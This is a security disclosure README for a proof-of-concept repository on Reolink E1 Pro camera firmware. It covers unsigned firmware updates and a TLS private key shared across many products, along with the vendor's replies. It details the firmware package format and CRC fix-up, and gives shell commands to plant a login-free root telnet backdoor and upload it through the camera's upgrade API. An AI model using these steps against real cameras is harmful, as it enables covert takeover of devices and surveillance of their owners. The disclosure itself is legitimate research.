# re0link

## TLDR

Two bugs in Reolink firmware. Both reported to Reolink in December 2026.

**1. Unsigned firmware update (CWE-347).** The Reolink E1 Pro updater checks three things: the pak magic, a board ID string, and a CRC-32. There is no signature and no secure boot on the `app` partition. I rebuilt the stock pak with a 1 KB telnetd, fixed the CRC, and uploaded it through the normal authenticated `Upgrade` API. The camera rebooted with a root shell on port 23 and reports the version string I chose. There is also no anti-rollback, so the same path flashes any older build.

**2. Shared TLS key across the fleet (CWE-321).** Every Reolink firmware image I checked ships the same HTTPS private key and certificate (`self.key` md5 `0206283fd94ad3e524faa22252522433`). I swept every latest firmware on Reolink's download center: the identical pair is in 75 product/hardware/firmware combinations across 67 products, build dates June 2023 through October 2026.

POCs for both are in `poc/`.

## Background

The target is a Reolink E1 Pro indoor camera, hardware `IPC_NT1NA45MP`, firmware `v3.1.0.4417_2412122130`. It is a Novatek NA51089 (Cortex-A9, Linux 4.19.91) running a squashfs app image on mtd5.

Firmware packages (`.pak`) are served publicly from Reolink's CDN. The camera accepts them through its normal `UpgradePrepare` + `Upgrade` HTTP API with an admin session.

## Bug 1: unsigned firmware

The `upgrade` binary validates a pak with exactly: magic `0x32725913`, a board ID string match, and a CRC-32. There is no RSA/ECDSA/SHA verification anywhere and no secure boot on `app`. The flash decision per section is "embedded version differs from installed version", which also permits downgrades.

The pak format:

```
0x000  u32  magic 0x32725913
0x004  u32  CRC field
0x00c  section table, 6 x 0x40-byte records (loader, fdt, uboot, kernel, rootfs, app)
         +0x00 name (16)
         +0x20 version (16)
         +0x38 file offset
         +0x3c size
0x34c  mtd table (name + /dev/mtdN)
0x728  section data
```

CRC scheme, validated byte-for-byte against the stock pak:

```
crc = crc32_raw(0, data[0x728:])
crc = crc32_raw(crc, u32_le(2))
crc = crc32_raw(crc, header[0xC:0x34C])
store at header+4
```

`crc32_raw` is the standard reflected CRC-32 table with init 0 and no final inversion.

### The backdoor

The `app` section is a UBI image holding a squashfs (gzip, 16 KB blocks). There is only ~31 KB of headroom in the volume, so the backdoor is tiny: `ttd.c` is a 1,040-byte static ARM telnetd written with raw syscalls. It listens on port 23, forks per connection, dup2s the socket to 0/1/2, and execs `/bin/sh` with no login.

Install it at `/mnt/app/ttd`, add `/mnt/app/ttd &` to `vg_boot.sh`, and bump `version_file` and `version.json` (`main_ver` `4419_8888888888`) so the updater flashes the section.

### Rebuild

```bash
# modify the extracted app/ tree (see above), then:
mksquashfs app/ app-new.squashfs -comp gzip -b 16384 -all-root -noappend
truncate -s <Filesystem size> app-new.squashfs
cat > app.ini <<EOF
[app]
mode=ubi
image=<abs path>/app-new.squashfs
vol_id=0
vol_type=dynamic
vol_name=app
EOF
ubinize -o app-new.ubi -m 2048 -p 131072 app.ini
python3 poc/1-unsigned-firmware/build_pwn_pak.py stock.pak app-new.ubi pwn.pak

python3 poc/1-unsigned-firmware/pwn_upload.py <camera-ip> <admin-password> pwn.pak \
  "IPC_NT1NA45MP.4419_8888888888.E1-Pro.5MP.WIFI18.PT.REOLINK.pak"

sleep 60
nc <camera-ip> 23
# uid=0(root)
```

`pwn_upload.py` does `Login` -> `UpgradePrepare` -> chunked `Upgrade` (40960-byte chunks, multipart file part `upgrade-package`, filename `<pakname>&<uuid>&<seq>&<total>`).

The camera stays fully functional: HTTP, RTSP, ONVIF, PTZ, and the app all work.

## Bug 2: the hardcoded TLS key

Every firmware image ships the same RSA private key and self-signed certificate (`CN=CERTIFICATE`, generated 2023-05-12). HTTPS is off by default, but when a user enables it nginx serves this key.

Anyone with the public firmware can impersonate an affected camera and, for RSA key-exchange sessions, decrypt captured traffic.

The same class was reported in 2022 as CVE-2022-21199 (an older 2016 key on the RLC-410W). That fix moved the key out of the webroot. It did not stop the hardcoding, and the replacement key was itself shared fleet-wide. The original 2016 key is still downloadable in six builds.

### Sweep

`poc/2-hardcoded-tls-key/sweep.py` enumerates the download center, downloads the latest firmware per product/hardware, extracts the pak and inner filesystem, and records every `self.key` / `self.crt` md5.

```bash
uv run poc/2-hardcoded-tls-key/sweep.py --workers 6
```

Or check one image by hand: extract the firmware, find `self.key`, run `md5sum self.key`.

## Vendor response

Reolink replied to both reports.

On the unsigned firmware:

> This is a known matter within our team, and we plan to further improve the firmware signature verification mechanism in future updates.
>
> Regarding the severity assessment, we do not agree with the rating proposed in your report. An attacker would first need to obtain administrator privileges, and firmware packages cannot be uploaded remotely. Based on our internal assessment, we classify this matter as a low-severity security issue.

On the shared TLS key:

> The HTTPS functionality on Reolink devices is disabled by default.
>
> When users choose to enable HTTPS, the system explicitly warns them of the potential security risks and recommends that they upload and use their own private certificates.

## Notes to Reolink

The upgrade API does require admin credentials. But the firmware is uploaded over the network, and I did it over the network. "Cannot be uploaded remotely" ignores the session-token path, a man-in-the-middle position during an update, and a compromised update channel. There is also no anti-rollback.

For the TLS key: default-off lowers exposure, but it does not fix the shared key once HTTPS is on. A warning that tells users to bring their own certificate is not a fix for the default.

Both were reported to Reolink in December 2026. CVE requests are being prepared for MITRE (Reolink is not a CNA).

## Layout

```
poc/
  1-unsigned-firmware/
    parse_pak.py, extract_pak.py   pak container parser / extractor
    build_pwn_pak.py               swap the app section, fix CRC
    pwn_upload.py                  login + UpgradePrepare + chunked Upgrade
    ttd.c, ttd                     1 KB static ARM telnetd
  2-hardcoded-tls-key/
    sweep.py                       fleet-wide key sweep
```

Requires `unsquashfs`, `ubireader_extract_file`, `unzip`, and Python 3 with `requests`.
